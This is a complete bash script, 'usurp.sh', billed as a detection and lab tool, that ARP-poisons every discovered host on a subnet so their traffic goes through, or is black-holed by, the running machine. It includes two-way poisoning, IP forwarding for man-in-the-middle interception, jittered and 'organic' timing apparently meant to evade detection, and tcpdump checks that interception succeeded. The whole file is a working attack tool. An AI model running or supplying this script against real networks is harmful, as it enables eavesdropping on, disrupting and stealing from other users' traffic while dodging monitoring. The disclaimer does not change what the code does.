#!/usr/bin/env bash
#
# usurp.sh - subnet-wide ARP poisoner for detection/lab testing
#
# Poisons live hosts on the local subnet so they believe the default gateway
# lives at this machine's MAC - usurping the gateway's place on the segment.
# Optionally poisons the gateway about each host too, which is required if you
# want traffic to actually flow through you.
#
# Linux + macOS. Requires root, arpspoof (dsniff), and optionally nmap/tcpdump.
#
# https://github.com/<you>/usurp
# MIT licensed. Use only on networks you own or are authorised to test.
#
set -uo pipefail

VERSION="2.1.0"
PROG="${0##*/}"

OS=""; IF=""; GW=""; IP=""; PREFIX=""; SUBNET=""; MYMAC=""; GWMAC=""
FORWARD=0
RESTORE=0
ONE_WAY=0
NO_SCAN=0
ASSUME_YES=0
ORGANIC=0
STRICT=0
VERIFY=0
VERIFY_TIMEOUT=6
RATE=4
JITTER=40
WINDOW=""
DURATION=""
ORIG_FORWARD=""
PIDS=()
DELAYS=()      # precomputed inter-host delay schedule
HOSTS=()      # "ip<TAB>mac<TAB>vendor"
TARGETS=()
FAILED=0

# ---------------------------------------------------------------- output ----
if [ -t 1 ]; then
  R=$'\e[31m'; G=$'\e[32m'; Y=$'\e[33m'; C=$'\e[36m'; B=$'\e[1m'; N=$'\e[0m'
else
  R=""; G=""; Y=""; C=""; B=""; N=""
fi
say()  { printf '%s[*]%s %s\n' "$C" "$N" "$*"; }
ok()   { printf '%s[+]%s %s\n' "$G" "$N" "$*"; }
warn() { printf '%s[!]%s %s\n' "$Y" "$N" "$*" >&2; }
die()  { printf '%s[x]%s %s\n' "$R" "$N" "$*" >&2; exit 1; }

usage() {
  cat <<EOF
$PROG $VERSION - ARP poison sweep for detection testing

Usage: sudo $PROG [options]

Discovery
  -i IFACE            Interface (default: from routing table)
  -g GATEWAY          Gateway to impersonate (default: auto-detect)
  -t LIST             Comma-separated targets, skip discovery
  -n                  No nmap; use the ARP/neighbour table only

Traffic
  -f                  Allow IPv4 forwarding so traffic passes through
                      Default leaves forwarding off, black-holing poisoned traffic
  -o                  One-way poison only (hosts told about gateway; gateway not told)

Timing
  -R RATE             Poison rate in hosts/second (default: $RATE)
  -j PERCENT          Random jitter as a percentage of the interval (default: $JITTER)
  -w SECONDS          Spread all targets across this window instead of using -R
  -O                  Organic mode: shuffle order and use a long-tailed
                      (exponential) inter-host delay instead of a fixed cadence
  -d SECONDS          Hold the poison this long, then stop and clean up
                      (default: run until Ctrl-C)

Verification
  -V                  Capture and classify post-poison traffic per host
  -T SECONDS          Verification capture window (default: $VERIFY_TIMEOUT)
  -s                  Exit non-zero if any host fails verification

Other
  -r                  Restore forwarding + flush ARP cache on exit
  -y                  Do not prompt for confirmation
  -v                  Print version
  -h                  This help

Examples
  sudo $PROG -y
  sudo $PROG -f -r -V
  sudo $PROG -d 300 -V -r -y
  sudo $PROG -O -R 1 -t 10.0.0.20,10.0.0.21 -f
  sudo $PROG -w 120 -V -s -r
EOF
}

# ------------------------------------------------------------------ args ----
ARGS=()
while [ $# -gt 0 ]; do
  case "$1" in
    --rate)           ARGS+=(-R "$2"); shift 2 ;;
    --jitter)         ARGS+=(-j "$2"); shift 2 ;;
    --window)         ARGS+=(-w "$2"); shift 2 ;;
    --duration)       ARGS+=(-d "$2"); shift 2 ;;
    --verify)         ARGS+=(-V); shift ;;
    --verify-timeout) ARGS+=(-T "$2"); shift 2 ;;
    --organic)        ARGS+=(-O); shift ;;
    --strict)         ARGS+=(-s); shift ;;
    --one-way)        ARGS+=(-o); shift ;;
    --forward)        ARGS+=(-f); shift ;;
    --restore)        ARGS+=(-r); shift ;;
    --no-scan)        ARGS+=(-n); shift ;;
    --yes)            ARGS+=(-y); shift ;;
    --version)        ARGS+=(-v); shift ;;
    --help)           ARGS+=(-h); shift ;;
    --)               shift; while [ $# -gt 0 ]; do ARGS+=("$1"); shift; done ;;
    *)                ARGS+=("$1"); shift ;;
  esac
done
set -- ${ARGS[@]+"${ARGS[@]}"}

while getopts ":i:g:t:R:j:w:T:d:VofrnyvhsO" opt; do
  case "$opt" in
    i) IF="$OPTARG" ;;
    g) GW="$OPTARG" ;;
    t) IFS=',' read -r -a TARGETS <<<"$OPTARG" ;;
    R) RATE="$OPTARG" ;;
    j) JITTER="$OPTARG" ;;
    w) WINDOW="$OPTARG" ;;
    T) VERIFY_TIMEOUT="$OPTARG" ;;
    d) DURATION="$OPTARG" ;;
    V) VERIFY=1 ;;
    O) ORGANIC=1 ;;
    s) STRICT=1 ;;
    o) ONE_WAY=1 ;;
    f) FORWARD=1 ;;
    r) RESTORE=1 ;;
    n) NO_SCAN=1 ;;
    y) ASSUME_YES=1 ;;
    v) echo "$PROG $VERSION"; exit 0 ;;
    h) usage; exit 0 ;;
    :) die "option -$OPTARG needs an argument" ;;
    *) die "unknown option -$OPTARG (try -h)" ;;
  esac
done

is_posnum() { awk -v v="$1" 'BEGIN{ exit !(v ~ /^[0-9]*\.?[0-9]+$/ && v+0 > 0) }'; }
is_num()    { awk -v v="$1" 'BEGIN{ exit !(v ~ /^[0-9]*\.?[0-9]+$/) }'; }

is_posnum "$RATE"    || die "-R/--rate must be a positive number"
is_num    "$JITTER"  || die "-j/--jitter must be a number"
is_posnum "$VERIFY_TIMEOUT" || die "-T/--verify-timeout must be a positive number"
if [ -n "$WINDOW" ];   then is_posnum "$WINDOW"   || die "-w/--window must be a positive number"; fi
if [ -n "$DURATION" ]; then is_posnum "$DURATION" || die "-d/--duration must be a positive number"; fi

# -------------------------------------------------------------- platform ----
case "$(uname -s)" in
  Linux)  OS=linux ;;
  Darwin) OS=macos ;;
  *)      die "unsupported platform '$(uname -s)' - Linux and macOS only" ;;
esac

[ "$(id -u)" -eq 0 ] || die "must run as root: sudo $PROG ..."

command -v arpspoof >/dev/null 2>&1 || die "arpspoof not found.
  Linux:  sudo apt install dsniff   (or your distro's dsniff package)
  macOS:  brew install dsniff
  or run: ./install-deps.sh"

if [ "$NO_SCAN" -eq 0 ] && ! command -v nmap >/dev/null 2>&1; then
  warn "nmap not found - falling back to the ARP cache (fewer hosts found)"
  NO_SCAN=1
fi

if [ "$VERIFY" -eq 1 ] && ! command -v tcpdump >/dev/null 2>&1; then
  warn "tcpdump not found - verification disabled"
  VERIFY=0
fi

# -------------------------------------------------------------- net info ----
get_route() {
  if [ "$OS" = linux ]; then
    local line
    line=$(ip -4 route show default 2>/dev/null | head -n1)
    [ -n "$line" ] || return 1
    [ -n "$GW" ] || GW=$(awk '{for(i=1;i<NF;i++) if($i=="via") print $(i+1)}' <<<"$line")
    [ -n "$IF" ] || IF=$(awk '{for(i=1;i<NF;i++) if($i=="dev") print $(i+1)}' <<<"$line")
  else
    local out
    out=$(route -n get default 2>/dev/null) || return 1
    [ -n "$GW" ] || GW=$(awk '/gateway:/ {print $2}' <<<"$out")
    [ -n "$IF" ] || IF=$(awk '/interface:/ {print $2}' <<<"$out")
  fi
  [ -n "$GW" ] && [ -n "$IF" ]
}

mask_to_prefix() {
  local m=$1 bits=0 o
  case "$m" in
    0x*)
      m=$(printf '%d' "$m")
      while [ "$m" -gt 0 ]; do bits=$(( bits + (m & 1) )); m=$(( m >> 1 )); done ;;
    *)
      for o in ${m//./ }; do
        while [ "$o" -gt 0 ]; do bits=$(( bits + (o & 1) )); o=$(( o >> 1 )); done
      done ;;
  esac
  echo "$bits"
}

ip_to_int() { local a b c d; IFS=. read -r a b c d <<<"$1"; echo $(( (a<<24)|(b<<16)|(c<<8)|d )); }
int_to_ip() { echo "$(( ($1>>24)&255 )).$(( ($1>>16)&255 )).$(( ($1>>8)&255 )).$(( $1&255 ))"; }

get_local() {
  if [ "$OS" = linux ]; then
    local cidr
    cidr=$(ip -4 -o addr show dev "$IF" scope global 2>/dev/null | awk '{print $4; exit}')
    [ -n "$cidr" ] || return 1
    IP=${cidr%/*}; PREFIX=${cidr#*/}
  else
    local out m
    out=$(ifconfig "$IF" 2>/dev/null) || return 1
    IP=$(awk '/inet /{print $2; exit}' <<<"$out")
    m=$(awk '/inet /{print $4; exit}' <<<"$out")
    [ -n "$IP" ] && [ -n "$m" ] || return 1
    PREFIX=$(mask_to_prefix "$m")
  fi
  [ -n "$IP" ] && [ -n "$PREFIX" ]
}

get_mac() {
  if [ "$OS" = linux ]; then
    cat "/sys/class/net/$IF/address" 2>/dev/null ||
      ip -o link show dev "$IF" 2>/dev/null | awk '{print $17; exit}'
  else
    ifconfig "$IF" 2>/dev/null | awk '/ether/ {print $2; exit}'
  fi
}

network_of() {
  local mask=$(( PREFIX == 0 ? 0 : (0xFFFFFFFF << (32 - PREFIX)) & 0xFFFFFFFF ))
  int_to_ip $(( $(ip_to_int "$1") & mask ))
}

get_route  || die "could not determine default gateway (use -g and -i)"
get_local  || die "could not read IPv4 address on $IF (use -i)"
MYMAC=$(get_mac); [ -n "$MYMAC" ] || die "could not read MAC on $IF"
SUBNET="$(network_of "$IP")/$PREFIX"
[ "$(ip_to_int "$IP")" -ne "$(ip_to_int "$GW")" ] || die "gateway and local IP are identical"

resolve_mac() {
  local ip=$1 mac=""
  if [ "$OS" = linux ]; then
    mac=$(ip neigh show "$ip" dev "$IF" 2>/dev/null | awk '/lladdr/ {print $5; exit}')
  else
    mac=$(arp -n "$ip" 2>/dev/null | awk -v i="$ip" '$1==i || $2=="("i")" {print $4; exit}')
    [ -n "$mac" ] || mac=$(arp -n "$ip" 2>/dev/null |
      sed -n 's/.* at \([0-9a-fA-F:]\{11,17\}\).*/\1/p' | head -n1)
  fi
  printf '%s' "$mac"
}

# -------------------------------------------------------------- discovery ----
parse_nmap() {
  awk '
    /^Nmap scan report for / { ip=$NF; next }
    /^MAC Address: / {
      mac=$3; v=""
      for (i=4; i<=NF; i++) v = v (i>4 ? " " : "") $i
      gsub(/[()]/, "", v); if (v == "") v = "-"
      if (ip != "") { print ip "\t" mac "\t" v; ip="" }
    }'
}

parse_cache() {
  if [ "$OS" = linux ]; then
    ip neigh show dev "$IF" 2>/dev/null | awk '/lladdr/ && $1 ~ /^[0-9]/ {print $1"\t"$5"\t-"}'
  else
    # macOS arp may not support -i on every release; fall back to the full table.
    { arp -an -i "$IF" 2>/dev/null || arp -an 2>/dev/null; } |
      sed -n 's/.*(\([0-9][0-9.]*\)) at \([0-9a-fA-F:]\{11,17\}\).*/\1\t\2\t-/p'
  fi
}

discover() {
  local raw=""
  if [ "$NO_SCAN" -eq 0 ]; then
    say "scanning $SUBNET ..." >&2
    raw=$(nmap -sn -n --max-retries 1 --host-timeout 5s "$SUBNET" 2>/dev/null | parse_nmap)
  fi
  [ -n "$raw" ] || raw=$(parse_cache)
  [ -n "$raw" ] || { echo ""; return; }
  printf '%s\n' "$raw" | awk -F'\t' -v me="$IP" '
    $1 == me { next }
    $1 !~ /^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$/ { next }
    !seen[$1]++ { print }'
}

# ---------------------------------------------------------------- targets ----
if [ "${#TARGETS[@]}" -eq 0 ]; then
  say "discovering live hosts on $SUBNET"
  while IFS=$'\t' read -r hip hmac hvendor; do
    [ -n "${hip:-}" ] || continue
    HOSTS+=("$hip"$'\t'"${hmac:-?}"$'\t'"${hvendor:--}")
    [ "$hip" = "$GW" ] || TARGETS+=("$hip")
  done < <(discover)
else
  # Explicit -t: don't run a loud subnet scan just to populate the table.
  keep=()
  for hip in "${TARGETS[@]}"; do
    [ -n "${hip:-}" ] || continue
    if [ "$hip" = "$GW" ]; then
      warn "skipping gateway $hip in target list"
      continue
    fi
    hmac=$(resolve_mac "$hip"); [ -n "$hmac" ] || hmac="?"
    HOSTS+=("$hip"$'\t'"$hmac"$'\t'"-")
    keep+=("$hip")
  done
  TARGETS=(${keep[@]+"${keep[@]}"})
fi

# ------------------------------------------------------------------ print ----
echo
printf '%sinterface%s  %s   mac %s\n' "$B" "$N" "$IF" "$MYMAC"
printf '%sgateway  %s  %s%s%s\n' "$B" "$N" "$Y" "$GW" "$N"
printf '%slocal    %s  %s/%s   subnet %s%s\n' "$B" "$N" "$IP" "$PREFIX" "$SUBNET" "$N"
echo

if [ "${#HOSTS[@]}" -gt 0 ]; then
  printf '%s%-16s %-18s %s%s\n' "$B" "IP" "MAC" "LIKELY VENDOR" "$N"
  printf '%s\n' "------------------------------------------------------------"
  for h in "${HOSTS[@]}"; do
    IFS=$'\t' read -r hip hmac hvendor <<<"$h"
    tag=""
    [ "$hip" = "$GW" ] && tag="  <- gateway"
    printf '%-16s %-18s %s%s\n' "$hip" "$hmac" "$hvendor" "$tag"
  done
else
  warn "no live hosts found (try a manual -t, or drop -n)"
fi
echo

[ "${#TARGETS[@]}" -gt 0 ] || die "nothing to poison"

GWMAC=$(resolve_mac "$GW")
if [ -n "$GWMAC" ]; then
  say "gateway MAC: $GWMAC"
else
  warn "gateway MAC unknown - verification will be weaker"
fi

# ----------------------------------------------------------------- timing ----
if [ -n "$WINDOW" ]; then
  MEAN_DELAY=$(awk -v w="$WINDOW" -v n="${#TARGETS[@]}" 'BEGIN{ printf "%.4f", w / (n > 1 ? n - 1 : 1) }')
else
  MEAN_DELAY=$(awk -v r="$RATE" 'BEGIN{ printf "%.4f", 1 / r }')
fi

# Precompute the whole inter-host schedule in ONE awk run so srand() is seeded
# exactly once. Seeding per-call (the old next_delay) collided whenever two
# hosts fired in the same wall-clock second, collapsing jitter/organic timing
# to a constant - which quietly defeated the entire point of -j/-O.
build_delays() {
  local n=$1 d
  DELAYS=()
  [ "$n" -gt 1 ] || return 0
  while IFS= read -r d; do DELAYS+=("$d"); done < <(
    awk -v m="$MEAN_DELAY" -v j="$JITTER" -v organic="$ORGANIC" -v n="$n" '
      BEGIN {
        srand()
        for (k = 1; k < n; k++) {
          if (organic) {
            u = rand(); if (u <= 0) u = 0.0001
            base = -m * log(u)
          } else {
            base = m
          }
          d = base + (j / 100) * base * (2 * rand() - 1)
          if (d < 0.02) d = 0.02
          printf "%.3f\n", d
        }
      }'
  )
}

# Fisher-Yates in a single awk run (one srand). The old version appended the
# shuffled list back onto TARGETS instead of replacing it, so every host got
# queued - and poisoned - twice.
shuffle_targets() {
  local line
  local shuffled=()
  while IFS= read -r line; do shuffled+=("$line"); done < <(
    printf '%s\n' "${TARGETS[@]}" | awk '
      BEGIN { srand() }
      { a[NR] = $0 }
      END {
        for (k = NR; k > 1; k--) {
          r = int(rand() * k) + 1
          t = a[k]; a[k] = a[r]; a[r] = t
        }
        for (k = 1; k <= NR; k++) print a[k]
      }'
  )
  TARGETS=(${shuffled[@]+"${shuffled[@]}"})
}

# ------------------------------------------------------------- forwarding ----
get_forward() {
  if [ "$OS" = linux ]; then sysctl -n net.ipv4.ip_forward 2>/dev/null
  else sysctl -n net.inet.ip.forwarding 2>/dev/null; fi
}

set_forward() {
  if [ "$OS" = linux ]; then sysctl -qw net.ipv4.ip_forward="$1"
  else sysctl -qw net.inet.ip.forwarding="$1"; fi
}

ORIG_FORWARD=$(get_forward)
if [ "$FORWARD" -eq 1 ]; then
  say "forwarding: ON (traffic passes through this box)"
else
  say "forwarding: OFF (poisoned traffic is black-holed)"
fi
[ "$RESTORE" -eq 1 ] && say "restore-on-exit: ON (original value: ${ORIG_FORWARD:-unknown})"

if [ "$ORGANIC" -eq 1 ]; then
  shuffle_targets
  say "mode: organic (shuffled order, long-tailed delay, mean $(printf '%.2f' "$MEAN_DELAY")s)"
else
  say "mode: fixed cadence (mean $(printf '%.2f' "$MEAN_DELAY")s, jitter ${JITTER}%)"
fi
build_delays "${#TARGETS[@]}"
say "${#TARGETS[@]} target(s) queued"
[ -n "$DURATION" ] && say "run duration: ${DURATION}s then auto-stop"

if [ "$ASSUME_YES" -eq 0 ]; then
  printf '\n%sPoison %d host(s) on %s? [y/N]%s ' "$B" "${#TARGETS[@]}" "$IF" "$N"
  read -r reply
  case "$reply" in y|Y|yes|YES) ;; *) die "aborted" ;; esac
fi

# ---------------------------------------------------------------- cleanup ----
restore_net() {
  say "restoring network config"
  if [ -n "$ORIG_FORWARD" ]; then set_forward "$ORIG_FORWARD"; fi
  case "$OS" in
    linux) ip neigh flush dev "$IF" >/dev/null 2>&1 ;;
    macos) arp -d -a >/dev/null 2>&1 ;;
  esac
  ok "local ARP cache flushed; remote hosts recover as entries expire"
}

cleanup() {
  local rc=$?
  trap - EXIT INT TERM
  if [ "${#PIDS[@]}" -gt 0 ]; then
    say "stopping ${#PIDS[@]} arpspoof process(es)"
    kill "${PIDS[@]}" 2>/dev/null
    wait 2>/dev/null
  fi
  [ "$RESTORE" -eq 1 ] && restore_net
  echo
  ok "done"
  # -s must win regardless of how we exit: the run normally ends on Ctrl-C
  # (rc=130) or a -d timeout, so checking strict failure only after `wait`
  # never fired.
  if [ "$STRICT" -eq 1 ] && [ "$FAILED" -eq 1 ]; then exit 1; fi
  exit "$rc"
}
trap cleanup EXIT INT TERM

# ----------------------------------------------------------------- poison ----
if [ "$FORWARD" -eq 1 ]; then set_forward 1; else set_forward 0; fi

i=0
for t in "${TARGETS[@]}"; do
  arpspoof -i "$IF" -t "$t" "$GW" >/dev/null 2>&1 &
  PIDS+=($!)
  ok "$t told: $GW is at our MAC"
  if [ "$ONE_WAY" -eq 0 ]; then
    arpspoof -i "$IF" -t "$GW" "$t" >/dev/null 2>&1 &
    PIDS+=($!)
    ok "gateway told: $t is at our MAC"
  fi
  i=$((i + 1))
  if [ "$i" -lt "${#TARGETS[@]}" ]; then sleep "${DELAYS[$((i - 1))]:-$MEAN_DELAY}"; fi
done

# --------------------------------------------------------------- verify ----
verify_all() {
  [ "$VERIFY" -eq 1 ] || return 0
  [ -n "$GWMAC" ] || { warn "no gateway MAC - skipping verification"; return 0; }

  local list=() macs=() filter="" t m cap color
  for t in "${TARGETS[@]}"; do
    m=$(resolve_mac "$t")
    if [ -z "$m" ] || [ "$m" = "?" ]; then
      continue
    fi
    list+=("$t|$m")
    macs+=("$m")
    filter="$filter${filter:+ or }ether src $m"
    [ "${#list[@]}" -ge 40 ] && break
  done
  [ "${#list[@]}" -gt 0 ] || { warn "no target MACs resolved - skipping verification"; return 0; }
  [ "${#list[@]}" -lt "${#TARGETS[@]}" ] &&
    warn "verifying first ${#list[@]} of ${#TARGETS[@]} targets"

  say "capturing ${VERIFY_TIMEOUT}s to classify traffic (hosts must be talking)"
  cap=$(mktemp "${TMPDIR:-/tmp}/usurp.XXXXXX")
  tcpdump -i "$IF" -n -e -q -s 96 -l "$filter" >"$cap" 2>/dev/null &
  local tpid=$!
  sleep "$VERIFY_TIMEOUT"
  kill "$tpid" 2>/dev/null; wait "$tpid" 2>/dev/null

  echo
  printf '%s%-16s %-10s %s%s\n' "$B" "HOST" "VERDICT" "EVIDENCE" "$N"
  printf '%s\n' "------------------------------------------------------------"

  local entry tip verdict ev
  for entry in "${list[@]}"; do
    tip=${entry%%|*}
    verdict=$(awk -v me="$MYMAC" -v gw="$GWMAC" -v myip="$IP" -v gwip="$GW" -v sm="$tip" '
      {
        s = $2; d = $4; sub(/,$/, "", d)
        if (s != sm) next
        n = split($0, p, ": "); tail = p[n]
        if (tail !~ />/) next
        split(tail, q, " > "); dst = q[2]; sub(/\.[0-9]+$/, "", dst)
        if (d == "ff:ff:ff:ff:ff:ff" && dst == gwip) { lost = 1; next }
        if (d == me && dst != myip) { pass = 1; next }
        if (d == gw && dst != myip) { bypass = 1; next }
      }
      END {
        if (pass) print "PASS";
        else if (bypass) print "BYPASS";
        else if (lost) print "LOST";
        else print "UNVERIFIED";
      }' "$cap")

    case "$verdict" in
      PASS)   ev="traffic routed to us";                    color=$G ;;
      BYPASS) ev="frames still to real gateway MAC";        color=$R; FAILED=1 ;;
      LOST)   ev="host re-ARPing for gateway";              color=$R; FAILED=1 ;;
      *)      ev="no frames seen (idle host?)";             color=$Y ;;
    esac
    printf '%-16s %s%-10s%s %s\n' "$tip" "$color" "$verdict" "$N" "$ev"
  done

  rm -f "$cap"
  echo
  if [ "$FAILED" -eq 1 ]; then
    warn "at least one host is not poisoned - check for a second poisoner,"
    warn "static ARP entries, or a switch with ARP inspection enabled"
  fi
}

verify_all

echo
if [ -n "$DURATION" ]; then
  say "holding poison for ${DURATION}s (Ctrl-C to stop early)"
  sleep "$DURATION"
else
  say "running - Ctrl-C to stop"
  wait
fi
